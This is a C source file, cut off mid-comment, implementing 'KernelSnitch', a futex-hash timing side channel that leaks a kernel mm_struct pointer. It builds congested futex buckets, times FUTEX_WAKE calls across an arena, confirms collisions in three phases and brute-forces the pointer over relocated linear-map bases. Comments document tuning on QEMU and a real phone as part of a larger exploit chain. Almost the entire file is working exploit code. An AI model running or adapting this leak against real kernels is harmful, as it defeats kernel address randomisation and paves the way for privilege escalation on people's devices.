/* KernelSnitch: leak current->mm through the private-futex bucket timing
 * channel, then brute-force the pointer.
 *
 * Verified against this kernel (round 26, gdb ground truth):
 *   hash_futex() = jhash2(key, offsetof(both.offset)/4, key->both.offset) & mask
 *   key words    = [ mm_lo, mm_hi, page_lo, page_hi ]  (page = addr - addr%PAGE)
 *   initval      = addr % PAGE_SIZE
 *   futex_hashsize = 0x400 (1024)
 *   check: jhash2(0x75ba0e00,0xffffffc0,0x485000,0,0x9ea) & 0x3ff == 630
 *          == the bucket pointer the kernel actually returned.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define KS_PAGE    4096u
#ifndef KS_THREADS
#define KS_THREADS 1024
#endif
#define KS_REPEATS 12
#ifndef KS_SCAN
#define KS_SCAN    4096
#endif
#define KS_CANDIDATES_PER_PAGE 1024
#define KS_TOPN    32
#define SLOW_NS    30000ull
/* Minimum three-phase-confirmed bucket collisions before the jhash search is
 * trusted.
 *
 * The reference uses 5, but the binding constraint is really the brute-force
 * acceptance below (KS_MIN_MATCHING): a mm must reproduce EVERY constraint, and
 * with 4 constraints a random 896-aligned pointer has ~(1/2048)^4 chance of
 * doing so.  Requiring 5 as a hard floor only threw away usable batches -- the
 * nested runs routinely land on exactly 4 (reclaim-r28l.log) after the groom
 * has taken part of the machine. */
#define KS_MIN_CONFIRMED 4
/* Minimum number of confirmed collisions the winning mm must reproduce. */
#define KS_MIN_MATCHING  4
/* How many times to retry rebuilding the pile in phase C before giving up. */
#define KS_REBUILD_ATTEMPTS 3
/* Pile health: how many times to try building it, and the minimum latency as a
 * multiple of an idle bucket.  Healthy runs measured 24x-55x. */
#ifndef KS_PILE_ATTEMPTS
#define KS_PILE_ATTEMPTS 4
#endif
/* The phone's pile ratio swings between ~3x and ~41x depending on background
 * load (work/logs/dev-probe-r1.log vs dev-groom-r2.log), so the device build
 * lowers the bar and retries more; the later phases still have to confirm the
 * collisions independently. */
#ifndef KS_PILE_MIN_X
#define KS_PILE_MIN_X    15
#endif
/* Per-thread stack.  The waiter only calls one syscall, so this is generous. */
#define KS_THREAD_STACK  (32u * 1024u)

static uint32_t *g_pile;
static volatile int g_ready, g_quit;
static unsigned g_hashmask = 0x3ff;
static pthread_t g_tids[KS_THREADS];
static unsigned g_made;
static uint64_t g_mm_stride;
static uint64_t g_mm_slab_bytes;
static unsigned g_mm_objects_per_slab;
static int g_mm_geom_valid;
static int g_meminfo_read;
static uint64_t g_mem_total_bytes;
static volatile uint64_t *g_shared_mm_result;
static volatile int *g_shared_mm_state;

void ksnitch_set_shared_result(volatile uint64_t *mm_result, volatile int *state)
{
    g_shared_mm_result = mm_result;
    g_shared_mm_state = state;
}

static int read_mm_cache_geometry(void)
{
    FILE *slabinfo = fopen("/proc/slabinfo", "r");
    if (!slabinfo)
        return -1;
    char line[512];
    while (fgets(line, sizeof(line), slabinfo)) {
        char name[64];
        unsigned active, total, object_size, objects_per_slab, pages_per_slab;
        if (sscanf(line, "%63s %u %u %u %u %u", name, &active, &total,
                   &object_size, &objects_per_slab, &pages_per_slab) == 6 &&
            strcmp(name, "mm_struct") == 0) {
            uint64_t stride = object_size;
            uint64_t slab = (uint64_t)pages_per_slab * KS_PAGE;
            unsigned objs = objects_per_slab;
            fclose(slabinfo);
            if (!stride || !objs || !slab)
                return -1;
            g_mm_stride = stride;
            g_mm_objects_per_slab = objs;
            g_mm_slab_bytes = slab;
            g_mm_geom_valid = 1;
            return 0;
        }
    }
    fclose(slabinfo);
    return -1;
}

static int read_mem_total_bytes(uint64_t *out)
{
    FILE *mf = fopen("/proc/meminfo", "r");
    if (!mf)
        return -1;
    char line[128];
    unsigned long long kb = 0;
    while (fgets(line, sizeof line, mf)) {
        if (sscanf(line, "MemTotal: %llu kB", &kb) == 1)
            break;
    }
    fclose(mf);
    if (!kb)
        return -1;
    *out = (uint64_t)kb * 1024ull;
    return 0;
}

/* Scan one address per PAGE, exactly like the reference implementation
 * (refs/ghostlock-hlk-al00/exploit/ghost1.c:389):
 *
 *     off = (size_t)i * KS_PAGE + ((size_t)i * 8u & (KS_PAGE - 1));
 *
 * so KS_SCAN pages are covered.  The earlier scheme here packed 1024 adjacent
 * 4-byte slots into every page, so KS_SCAN=16384 only spanned 16 pages (64KB).
 * That produced a "slow" cluster that was really one page plus its neighbours
 * sharing CPU costs, not a hash-bucket collision:
 *
 *   reclaim-r27k : 6 confirmed addresses inside 4 adjacent pages (36KB)
 *   verified run : 8 confirmed addresses across 8 far-apart pages (4MB)
 *
 * Spreading one candidate per page is what makes the slowdown attributable to
 * the bucket hash rather than to physical locality.
 */
static size_t candidate_offset(unsigned index)
{
    return (size_t)index * (size_t)KS_PAGE + (((size_t)index * 8u) & (KS_PAGE - 1));
}

static uint64_t now_ns(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ull + ts.tv_nsec;
}
static int cmp64(const void *a, const void *b)
{
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}
static uint64_t measure(uint32_t *p)
{
    uint64_t v[KS_REPEATS];
    for (int i = 0; i < KS_REPEATS; i++) {
        uint64_t a = now_ns();
        syscall(__NR_futex, p, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0);
        v[i] = now_ns() - a;
    }
    qsort(v, KS_REPEATS, sizeof(v[0]), cmp64);
    return (v[0] + v[1] + v[2] + v[3]) / 4;
}
static void *waiter(void *arg)
{
    (void)arg;
    /* g_ready means "about to block in FUTEX_WAIT".  It cannot mean "already
     * enqueued on the futex" -- the kernel gives us no observable event for
     * that -- so build_pile() additionally waits a settle period afterwards.
     *
     * The pile latency still varies with how many of the KS_THREADS actually
     * got a vCPU and blocked: measured spread for the same 128 threads was
     * 51.5us..113us, i.e. roughly "72 of 128 blocked" in the bad runs.  Rather
     * than chase that with thread bookkeeping, build_pile_checked() below
     * measures the pile and rebuilds it when it came out weak, which is the
     * property we actually care about. */
    __atomic_add_fetch(&g_ready, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&g_quit, __ATOMIC_ACQUIRE))
        syscall(__NR_futex, g_pile, FUTEX_WAIT_PRIVATE, 0, NULL, NULL, 0);
    return NULL;
}
static void drop_pile(void);

static unsigned build_pile(void)
{
    __atomic_store_n(&g_quit, 0, __ATOMIC_RELEASE);
    __atomic_store_n(&g_ready, 0, __ATOMIC_RELEASE);
    /* Small stacks are not a micro-optimisation here.
     *
     * Each thread costs its stack in committed memory, and with KS_THREADS in
     * the hundreds-to-thousands the default 8 MiB would reserve gigabytes for
     * threads that only ever make one syscall and block.  The reference
     * implementation uses 32 KiB for the same reason
     * (refs/ghostlock-hlk-al00/exploit/ghost1.c: pthread_attr_setstacksize).
     * The waiter body below uses a handful of bytes of stack, so 32 KiB is
     * ample and it lets many more threads reach FUTEX_WAIT inside the memory
     * the guest actually has. */
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, KS_THREAD_STACK);
    unsigned made = 0;
    for (; made < KS_THREADS; made++)
        if (pthread_create(&g_tids[made], &attr, waiter, NULL)) break;
    pthread_attr_destroy(&attr);
    g_made = made;
    int guard = 0;
    while (__atomic_load_n(&g_ready, __ATOMIC_ACQUIRE) != made && guard++ < 4000)
        sched_yield();
    /* Long enough for every waiter to actually enter FUTEX_WAIT and for the
     * per-CPU scheduler to settle.  Phase A and the phase-C rebuild share this,
     * so a shorter settle in C would make C look weaker than A for reasons that
     * have nothing to do with the bucket. */
    usleep(600000);
    return made;
}

/* Build a pile and verify it, rebuilding while it comes out weak.
 *
 * The pile's latency is the yardstick every later phase is measured against,
 * and for a fixed KS_THREADS it still varies widely -- measured 51.5us to
 * 113us for the same 128 threads across runs, because only as many threads as
 * actually get a vCPU can enqueue on the futex.  A weak pile makes phase A's
 * slow_threshold too low (so noise floods the candidate set) and makes phase C
 * unable to reach 10% of a pile it never had.
 *
 * Verifying the thing we depend on, instead of assuming it, is also what lets
 * the leak retry loop in mm_reclaim_probe distinguish "no collision this time"
 * from "the channel was never up".
 *
 * Returns the measured pile latency in *out_ns; 0 means the pile never became
 * usable. */
static unsigned build_pile_checked(uint64_t *out_ns, uint64_t empty_ns)
{
    unsigned made = 0;
    uint64_t best = 0;
    for (int attempt = 1; attempt <= KS_PILE_ATTEMPTS; attempt++) {
        made = build_pile();
        uint64_t t = measure(g_pile);
        printf("[ks] pile attempt %d: made=%u latency=%llu (%.1fx)\n",
               attempt, made, (unsigned long long)t,
               empty_ns ? (double)t / (double)empty_ns : 0.0);
        fflush(stdout);
        if (t > best)
            best = t;
        /* Require a clearly congested bucket: at least 15x an idle one.  Every
         * healthy run this round measured 24x-55x, so this only rejects the
         * genuinely degenerate piles. */
        if (empty_ns && t >= empty_ns * KS_PILE_MIN_X) {
            *out_ns = t;
            return made;
        }
        if (attempt < KS_PILE_ATTEMPTS) {
            drop_pile();
            /* Give the kernel time to reap the waiters before rebuilding on the
             * same address; otherwise the new pile competes with the old one's
             * teardown. */
            usleep(400000);
        }
    }
    *out_ns = best;
    return made;
}
static void drop_pile(void)
{
    /* Wake everyone, then JOIN them.
     *
     * Joining is not optional.  With a fixed `usleep` instead, a thread that
     * has not yet returned from FUTEX_WAIT when build_pile() clears g_quit
     * simply re-enters the wait loop on the same pile address, so phase C
     * "rebuilds" a pile that was never destroyed -- phase C then measures an
     * idle bucket while the code believes it is congested.
     *
     * That is exactly the signature seen in work/logs/reclaim-r27i.log:
     * phase A pile=52656ns (24.6x) but phase C candidates only reached
     * ~4550ns, barely twice the 2140ns empty bucket.  The verified run
     * (ksnitch-qemu-mm-verified.log) reached ~66000ns in phase C.
     *
     * Joining is slower, but it is the only way to make phase C mean what it
     * claims to mean. */
    __atomic_store_n(&g_quit, 1, __ATOMIC_RELEASE);
    syscall(__NR_futex, g_pile, FUTEX_WAKE_PRIVATE, 0x7fffffff, NULL, NULL, 0);

    unsigned joined = 0;
    for (unsigned i = 0; i < g_made; i++) {
        if (pthread_join(g_tids[i], NULL) == 0) joined++;
        g_tids[i] = 0;
    }
    if (joined != g_made)
        printf("[ks] warning: joined %u/%u pile threads\n", joined, g_made);
    g_made = 0;
    /* Give the kernel a moment to actually drop the last waiter. */
    usleep(150000);
}

#define JHASH_INITVAL 0xdeadbeefu
static inline uint32_t rol32(uint32_t w, int c){ return (w << c) | (w >> (32 - c)); }
static void jh_mix(uint32_t *pa, uint32_t *pb, uint32_t *pc)
{
    uint32_t a = *pa, b = *pb, c = *pc;
    a -= c; a ^= rol32(c,4);  c += b;
    b -= a; b ^= rol32(a,6);  a += c;
    c -= b; c ^= rol32(b,8);  b += a;
    a -= c; a ^= rol32(c,16); c += b;
    b -= a; b ^= rol32(a,19); a += c;
    c -= b; c ^= rol32(b,4);  b += a;
    *pa = a; *pb = b; *pc = c;
}
static uint32_t jh_final(uint32_t a, uint32_t b, uint32_t c)
{
    c ^= b; c -= rol32(b,14);
    a ^= c; a -= rol32(c,11);
    b ^= a; b -= rol32(a,25);
    c ^= b; c -= rol32(b,16);
    a ^= c; a -= rol32(c,4);
    b ^= a; b -= rol32(a,14);
    c ^= b; c -= rol32(b,24);
    return c;
}
static uint32_t jhash2(const uint32_t *k, uint32_t len, uint32_t init)
{
    uint32_t a = JHASH_INITVAL + (len << 2) + init, b = a, c = a;
    while (len > 3) {
        a += k[0]; b += k[1]; c += k[2];
        jh_mix(&a, &b, &c);
        len -= 3; k += 3;
    }
    switch (len) {
    case 3: c += k[2]; /* fallthrough */
    case 2: b += k[1]; /* fallthrough */
    case 1: a += k[0]; return jh_final(a, b, c);
    case 0: break;
    }
    return c;
}
static uint32_t ks_hash(uint64_t mm, uint64_t addr)
{
    uint32_t init = (uint32_t)(addr & (KS_PAGE - 1));
    uint64_t page = addr - init;
    uint32_t w[4] = { (uint32_t)mm, (uint32_t)(mm >> 32),
                      (uint32_t)page, (uint32_t)(page >> 32) };
    return jhash2(w, 4, init) & g_hashmask;
}

struct hit { uintptr_t addr; uint64_t ns1, ns2, ns3; };
static int desc(const void *a, const void *b)
{
    const struct hit *x = a, *y = b;
    return (x->ns1 < y->ns1) - (x->ns1 > y->ns1);
}

/* Candidate linear-map bases.
 *
 * This vendor kernel relocates the linear map at boot.  Measured across 109
 * recorded boots (work/logs/ 下的日志文件, the "memory  :" line printed by the
 * kernel), the base ranges over
 *
 *     0xffffffc000000000  ..  0xfffffffec0000000
 *
 * and every observed value is 1 GiB aligned, giving 252 distinct bases.  The
 * compile-time PAGE_OFFSET is the low end of that range (VA_BITS=39), so a
 * hard-coded base only works when the relocation happens to land there -- with
 * `nokaslr` on the command line.  Every run without `nokaslr` searched a
 * region that did not overlap the real linear map at all, which is why the
 * recovered mm always scored exactly 2 of N constraints and the pointer always
 * came out low and wrong (0xffffffc001...).
 */
#define KS_LINEAR_BASE_MIN 0xffffffc000000000ull
#define KS_LINEAR_BASE_MAX 0xfffffffec0000000ull
#define KS_LINEAR_BASE_STEP 0x40000000ull      /* 1 GiB */
#define KS_LINEAR_SIZE     0x80000000ull       /* 2 GiB floor for shrinkers */
#define KS_LINEAR_MAX      0x400000000ull       /* 16 GiB cap on the scan */

struct mm_search {
    uint64_t start, first_slab, slab_count, pile_addr;
    const struct hit *hits;
    int hit_count;
    uint64_t best_mm;
    int best_count;
};

static void *search_mm_range(void *argument)
{
    struct mm_search *search = argument;
    uint64_t limit = search->first_slab + search->slab_count;
    for (uint64_t slab_index = search->first_slab; slab_index < limit; slab_index++) {
        uint64_t slab = search->start + slab_index * g_mm_slab_bytes;
        for (uint64_t index = 0; index < g_mm_objects_per_slab; index++) {
            uint64_t mm = slab + index * g_mm_stride;
            uint32_t pile_bucket = ks_hash(mm, search->pile_addr);
            int matches = 0;
            for (int i = 0; i < search->hit_count; i++)
                if (ks_hash(mm, search->hits[i].addr) == pile_bucket)
                    matches++;
            if (matches > search->best_count) {
                search->best_count = matches;
                search->best_mm = mm;
            }
            if (matches == search->hit_count) {
                search->best_count = matches;
                search->best_mm = mm;
                return NULL;
            }
        }
    }
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);

    /* Geometry and MemTotal are read once per process (before setuid(2000)).
     * The same child process retries ksnitch_main up to GL_KS_ATTEMPTS times;
     * after the first attempt it runs as uid 2000 and can no longer open
     * /proc/slabinfo (root-only).  Cache both so retries do not depend on
     * privilege-gated files. */
    if (!g_mm_geom_valid) {
        if (read_mm_cache_geometry() < 0) {
            printf("[ks] cannot read mm_struct geometry from /proc/slabinfo\n");
            return 1;
        }
        printf("[ks] mm_struct cache stride=%llu slab_bytes=%llu objects_per_slab=%u\n",
               (unsigned long long)g_mm_stride,
               (unsigned long long)g_mm_slab_bytes, g_mm_objects_per_slab);
    }
    if (!g_meminfo_read) {
        g_meminfo_read = 1;
        if (read_mem_total_bytes(&g_mem_total_bytes) < 0) {
            g_mem_total_bytes = 0;
            printf("[ks] WARN: cannot read /proc/meminfo before setuid; "
                   "H6 falls back to the argv span\n");
        }
    }
    if (argc != 3) {
        printf("[ks] usage: ksnitch KERNEL_VA_START KERNEL_VA_END\n");
        if (g_shared_mm_state)
            __atomic_store_n(g_shared_mm_state, -2, __ATOMIC_RELEASE);
        return 2;
    }

    /* Deliberately NOT pinned to one CPU.
     *
     * The reference implementation pins (ghost1.c: pin_cpu(2)), and copying that
     * looked right -- but measured on this target it cost us the leak: with
     * pinning, three consecutive attempts confirmed 4, 4 and 4 collisions, while
     * the unpinned build in the same environment confirmed 7-13 and produced
     * MM_LEAKED on 4 of 4 runs (work/logs/ks-1024s-*.log,
     * reclaim-r28g.log vs reclaim-verify-3.log).
     *
     * The reason is that on TCG a single vCPU serialises the waiters, so the
     * bucket never accumulates as many queued threads as it does when the
     * scheduler spreads them over 8 vCPUs.  Spreading is what makes a colliding
     * bucket expensive.
     */

    setgid(2000); setuid(2000);
    /* commit_creds() clears pdeath_signal when the gid/uid actually change
     * (kernel/cred.c:628-636), which is exactly what happens when the parent
     * runs as root (QEMU harness).  Re-arm it now so the child still gets
     * cleaned up if the parent dies before the live child is hardened. */
    if (prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0) != 0)
        printf("[ks] WARN: re-arm PR_SET_PDEATHSIG failed errno=%d\n", errno);

    long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
    unsigned want = (unsigned)(256 * ncpu), hs = 1;
    while (hs < want) hs <<= 1;
    g_hashmask = hs - 1;
    printf("[ks] uid=%d ncpu=%ld hashsize=%u mask=%#x\n", getuid(), ncpu, hs, g_hashmask);
    fflush(stdout);

    g_pile = mmap(NULL, KS_PAGE, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if (g_pile == MAP_FAILED) {
        printf("[ks] mmap g_pile fail\n");
        return 1;
    }
    /* One candidate per page (see candidate_offset), so KS_SCAN candidates
     * need KS_SCAN pages, plus one spare for the trailing slot offset. */
    size_t arena_pages = (size_t)KS_SCAN + 1;
    size_t arena_len = arena_pages * KS_PAGE;
    uint32_t *arena = mmap(NULL, arena_len, PROT_READ|PROT_WRITE,
                           MAP_PRIVATE|MAP_ANONYMOUS|MAP_NORESERVE, -1, 0);
    if (arena == MAP_FAILED) {
        printf("[ks] mmap arena fail\n");
        munmap(g_pile, KS_PAGE);
        g_pile = NULL;
        return 1;
    }
    /* Touch every page: the scan probes one address per page, and a page that
     * was never faulted would not be populated at all (MAP_NORESERVE).  The
     * probe only reads, so the pages must exist before the timing loop. */
    for (size_t i = 0; i < arena_pages; i++)
        arena[i * (KS_PAGE / sizeof(uint32_t))] = 0;
    printf("[ks] PILE=%#llx ARENA=%#llx pages=%zu span=%zuMB\n",
           (unsigned long long)(uintptr_t)g_pile, (unsigned long long)(uintptr_t)arena,
           arena_pages, arena_len >> 20);
    fflush(stdout);

    /* Measure the empty bucket BEFORE the pile exists.
     *
     * Measuring it afterwards (as an earlier revision did) folds the cost of
     * 128 runnable threads competing for 8 TCG vCPUs into the baseline: the
     * empty bucket measured 4708ns with the pile live versus 2144-2220ns
     * without it (work/logs/ks-standalone-r27j.log vs reclaim-r27i.log).
     * That inflated baseline drags slow_threshold up with it (7062 instead of
     * ~3200), so almost nothing counts as "slow" -- nslow collapsed to 11 in
     * r27j against 749 in the verified run -- and the candidate set becomes
     * whatever noise squeaked over the bar.
     *
     * The empty measurement must describe an idle machine, so it is taken
     * here and the pile is built right after. */
    /* The baseline must be nonzero: on the device clock_gettime sometimes
     * returns the same value twice in a row, which made t_empty_a 0 and the
     * whole leak abort with "pile never became usable (best 22005 vs empty 0)"
     * (work/logs/dev-groom-r7.log).  Take the best of a few samples. */
    uint64_t t_empty_a = 0;
    for (int i = 0; i < 64 && !t_empty_a; i++) {
        t_empty_a = measure(arena + KS_PAGE/4);
        if (t_empty_a > 200000)      /* absurd for an empty bucket: retry */
            t_empty_a = 0;
    }
    uint64_t t_pile_a = 0;
    unsigned made = build_pile_checked(&t_pile_a, t_empty_a);
    if (!t_empty_a || t_pile_a < t_empty_a * KS_PILE_MIN_X) {
        if (g_shared_mm_state)
            __atomic_store_n(g_shared_mm_state, -1, __ATOMIC_RELEASE);
        printf("[ks] pile never became usable (best %llu vs empty %llu), abort\n",
               (unsigned long long)t_pile_a, (unsigned long long)t_empty_a);
        drop_pile();
        munmap(g_pile, KS_PAGE);
        munmap(arena, arena_len);
        g_pile = NULL;
        return 1;
    }
    uint64_t slow_threshold = (t_empty_a * 3) / 2;
    if (slow_threshold < 2500)
        slow_threshold = 2500;
    printf("[ks] A: made=%u pile=%llu empty(before)=%llu (%.1fx)\n", made,
           (unsigned long long)t_pile_a, (unsigned long long)t_empty_a,
           t_empty_a ? (double)t_pile_a/(double)t_empty_a : 0.0);
    fflush(stdout);

    /* Collect EVERY address that looked slow in phase A, not just the worst
     * KS_TOPN of them.
     *
     * Ranking by phase-A latency and keeping only the top 16 was wrong: the
     * slow set is a mixture of (a) addresses that genuinely share the pile's
     * futex bucket and (b) addresses that merely suffered CPU contention or
     * locality effects, and (b) often ranks higher.  In
     * work/logs/ks-standalone-r27l.log phase A was excellent (40.9x) yet the
     * 6 addresses that survived were mutually inconsistent -- the independent
     * oracle (work/ks-oracle.c) proves no mm satisfies more than 2 of them --
     * because the real collisions were pushed out of the top 16 by noise.
     *
     * Phase B is the cheap discriminator (the pile is gone, so a real
     * collision must go fast), so it should see the whole slow set.  Memory is
     * bounded by KS_SCAN entries. */
    struct hit *slow = calloc(KS_SCAN, sizeof(*slow));
    if (!slow) {
        printf("[ks] calloc slow set failed\n");
        drop_pile();
        munmap(g_pile, KS_PAGE);
        munmap(arena, arena_len);
        g_pile = NULL;
        return 1;
    }
    int nslow = 0;
    for (int i = 1; i <= KS_SCAN; i++) {
        size_t off = candidate_offset((unsigned)i);
        uint32_t *p = (uint32_t *)((char *)arena + off);
        uint64_t ns = measure(p);
        if (ns > slow_threshold && nslow < KS_SCAN) {
            slow[nslow].addr = (uintptr_t)p;
            slow[nslow].ns1 = ns;
            nslow++;
        }
    }
    printf("[ks] A: scan nslow(>%llu)=%d\n",
           (unsigned long long)slow_threshold, nslow);
    fflush(stdout);

    printf("[ks] A->B: tearing down\n"); fflush(stdout);
    drop_pile();
    /* Measure the now-empty bucket.  This is the baseline B and C are judged
     * against, and it is also the check that the teardown actually worked:
     * if t_dead is still close to t_pile_a the waiters never left, and every
     * later phase is meaningless.
     *
     * Losing this step is what made reclaim-r27e/f/g/h/i fail: phase C came
     * out at ~4550ns against an empty baseline of ~2140ns -- i.e. the rebuilt
     * pile was never congested -- yet the old code still "confirmed" those
     * addresses because it only compared ns3 to a low fixed threshold.
     * The reference implementation prints exactly this line
     * ("[ks] B: empty=... pile=... -> pile torn down"). */
    uint64_t t_dead = measure(arena + KS_PAGE/4);
    printf("[ks] B: empty=%llu pile=%llu -> %s\n",
           (unsigned long long)t_dead, (unsigned long long)t_pile_a,
           (t_dead * 4 < t_pile_a) ? "pile torn down" : "PILE STILL CONGESTED");
    if (t_dead * 4 >= t_pile_a) {
        if (g_shared_mm_state)
            __atomic_store_n(g_shared_mm_state, -1, __ATOMIC_RELEASE);
        printf("[ks] teardown ineffective, abort (timing channel unusable)\n");
        free(slow);
        munmap(g_pile, KS_PAGE);
        munmap(arena, arena_len);
        g_pile = NULL;
        return 1;
    }
    uint64_t fast_ceiling = t_dead + t_dead / 2;   /* "fast" = within 1.5x */
    printf("[ks] B: measuring (fast ceiling %llu)\n",
           (unsigned long long)fast_ceiling); fflush(stdout);

    /* Phase B over the whole slow set: keep EVERY address that goes fast
     * again once the pile is gone.
     *
     * Ranking by ns2 and keeping only the fastest KS_TOPN was wrong.  Phase A
     * is slow for two different reasons -- a genuine bucket collision, or
     * transient CPU contention -- and both look fast in phase B, so ordering
     * by ns2 does not separate them; it just truncates the set and prefers
     * whichever noise happened to be fastest.  Measured: with 408 slow
     * addresses trimmed to 32, phase C (rebuilt pile measured 42.6x, i.e. a
     * healthy channel) confirmed exactly 1 of them
     * (work/logs/ks-standalone-r27o.log).
     *
     * Phase C is the only phase that can actually distinguish the two, so it
     * has to see the full survivor set.  The cost is one timing sample per
     * survivor, which is bounded by nslow <= KS_SCAN. */
    struct hit *cand = calloc(nslow ? nslow : 1, sizeof(*cand));
    if (!cand) {
        printf("[ks] calloc candidate set failed\n");
        free(slow);
        munmap(g_pile, KS_PAGE);
        munmap(arena, arena_len);
        g_pile = NULL;
        return 1;
    }
    int ncand = 0;
    for (int i = 0; i < nslow; i++) {
        slow[i].ns2 = measure((uint32_t *)slow[i].addr);
        /* Two ways to qualify.  The absolute one is what the QEMU tuning used,
         * but on a real phone a single arena access has a floor of roughly a
         * microsecond (128 MB span, TLB misses), so the empty-bucket baseline
         * *1.5 is below that floor and nothing ever qualifies -- measured on
         * the device: t_dead=521, ceiling=781, and 0 of 19 slow addresses
         * dropped under it even though the pile was verifiably torn down.
         * A genuine bucket collision drops by an order of magnitude when the
         * pile goes away, so accepting a >=4x relative drop as well separates
         * it from contention noise without depending on the absolute floor. */
        if (slow[i].ns2 < fast_ceiling || slow[i].ns2 * 4 < slow[i].ns1)
            cand[ncand++] = slow[i];
    }
    printf("[ks] B: fast-again candidates: %d (of %d slow)\n", ncand, nslow);
    fflush(stdout);

    /* Rebuild on the SAME pile page: the confirmed addresses were slow because
     * they share the bucket of THIS address, so only re-congesting the same
     * address brings the slowdown back.
     *
     * The rebuild is retried, because the previous pile's threads may still be
     * draining when the new ones are created -- measured 22064ns (10.7x) on the
     * first rebuild of work/logs/reclaim-r28c.log's attempt 1, against a phase-A
     * pile of 92004ns (44.6x).  Aborting there throws away a healthy phase A
     * and B for a transient reason. */
    unsigned made2 = 0;
    uint64_t t_pile_c = 0;
    for (int rebuild = 1; rebuild <= KS_REBUILD_ATTEMPTS; rebuild++) {
        made2 = build_pile();
        t_pile_c = measure(g_pile);
        printf("[ks] C: made2=%u pile=%llu (%.1fx)%s\n", made2,
               (unsigned long long)t_pile_c,
               t_empty_a ? (double)t_pile_c / (double)t_empty_a : 0.0,
               rebuild > 1 ? " [rebuild retry]" : "");
        fflush(stdout);
        if (t_pile_c * 3 >= t_pile_a)
            break;
        if (rebuild < KS_REBUILD_ATTEMPTS) {
            printf("[ks] C: pile rebuild too weak (%llu vs %llu), retrying\n",
                   (unsigned long long)t_pile_c, (unsigned long long)t_pile_a);
            fflush(stdout);
            drop_pile();
        }
    }
    if (t_pile_c * 3 < t_pile_a) {
        if (g_shared_mm_state)
            __atomic_store_n(g_shared_mm_state, -1, __ATOMIC_RELEASE);
        printf("[ks] pile rebuild ineffective after %d tries (%llu vs %llu), abort\n",
               KS_REBUILD_ATTEMPTS, (unsigned long long)t_pile_c,
               (unsigned long long)t_pile_a);
        drop_pile();
        free(slow);
        free(cand);
        munmap(g_pile, KS_PAGE);
        munmap(arena, arena_len);
        g_pile = NULL;
        return 1;
    }

    struct hit *cons = calloc(ncand ? ncand : 1, sizeof(*cons));
    if (!cons) {
        printf("[ks] calloc confirmed set failed\n");
        drop_pile();
        free(slow);
        free(cand);
        munmap(g_pile, KS_PAGE);
        munmap(arena, arena_len);
        g_pile = NULL;
        return 1;
    }
    int ncons = 0;
    /* Phase C is the only phase that separates a real bucket collision from
     * CPU-contention noise: phase B just shows "fast again", which by then is
     * true of almost everything (measured 220 of 223 survivors in
     * work/logs/ks-standalone-r27p.log).
     *
     * So phase C has to answer "did this address get a meaningful share of
     * the pile's congestion back".  An absolute threshold cannot do that,
     * because how slow a congested bucket is depends on how many waiters
     * actually made it into FUTEX_WAIT this run.  The pile-relative ratio
     * measured across every run we have:
     *
     *   pile(A)=64200 -> ns3= 7864   = 12%   (gdb-verified mm)
     *   pile(A)=75380 -> ns3=66076   = 88%   (8/8 verified, oracle-confirmed)
     *   pile(C)=87636 -> ns3=21744   = 25%   (r27o, real collision)
     *   pile(C)=75112 -> ns3=15804   = 21%   (r27p, real collision)
     *   empty bucket  -> ns3 ~2100   =  3%
     *   contention-only -> 3364, 4652 = 4%, 6%   (r27p, noise)
     *
     * 10% of the live pile separates those two populations with margin on
     * both sides.  A dead pile cannot sneak through by ratio alone: phase C
     * verifies the rebuild reached 1/3 of phase A before this loop runs. */
    uint64_t rc_floor = (t_pile_c * 10) / 100;
    printf("[ks] C: confirming ns3 > %llu [10%% of this pile's %llu]\n",
           (unsigned long long)rc_floor, (unsigned long long)t_pile_c);
    fflush(stdout);
    for (int i = 0; i < ncand; i++) {
        cand[i].ns3 = measure((uint32_t *)cand[i].addr);
        /* Judge phase C only against the pile that phase C actually built.
         *
         * Mixing in slow_threshold (derived from the phase-A baseline) was a
         * mistake: the two piles are built separately and their latencies
         * differ, so the AND of two thresholds taken from two different piles
         * is not a meaningful test.  rc_floor already carries the semantics we
         * want -- "this address got back a meaningful share of the congestion". */
        if (cand[i].ns3 > rc_floor)
            cons[ncons++] = cand[i];
    }
    printf("[ks] C: confirmed: %d\n", ncons);
    for (int i = 0; i < ncons; i++)
        printf("[ks]   #%d addr=%#llx ns1=%llu ns2=%llu ns3=%llu\n", i,
               (unsigned long long)cons[i].addr, (unsigned long long)cons[i].ns1,
               (unsigned long long)cons[i].ns2, (unsigned long long)cons[i].ns3);
    fflush(stdout);

    /* The reference requires ncons >= 5 and accepts a brute-force answer only
     * at >= 4 matching constraints; with 2 constraints almost any pointer
     * satisfies the hash by chance, which is how a wrong mm got through. */
    if (ncons < KS_MIN_CONFIRMED) {
        if (g_shared_mm_state)
            __atomic_store_n(g_shared_mm_state, -1, __ATOMIC_RELEASE);
        printf("[ks] too few confirmed (%d < %d), abort\n", ncons,
               KS_MIN_CONFIRMED);
        drop_pile();
        free(slow);
        free(cand);
        free(cons);
        munmap(g_pile, KS_PAGE);
        munmap(arena, arena_len);
        g_pile = NULL;
        return 1;
    }
    uint64_t start = strtoull(argv[1], NULL, 0);
    uint64_t end = strtoull(argv[2], NULL, 0);

    /* Expand the caller's range into the real candidate bases.
     *
     * The caller passes a normalised hint (typically the compile-time
     * PAGE_OFFSET and PAGE_OFFSET+2G, which is what the launcher knows).  That
     * hint is only correct when the linear map was not relocated, so instead
     * of trusting it we take every 1 GiB-aligned base in the observed
     * relocation window and search all of them.  The hint is still honoured as
     * the *end* of the physical span to cover (argv[2] - argv[1]).
     *
     * 252 bases x 2 GiB / 896 B is ~600M hash evaluations, which the 4 worker
     * threads below chew through; the common case exits early the moment a mm
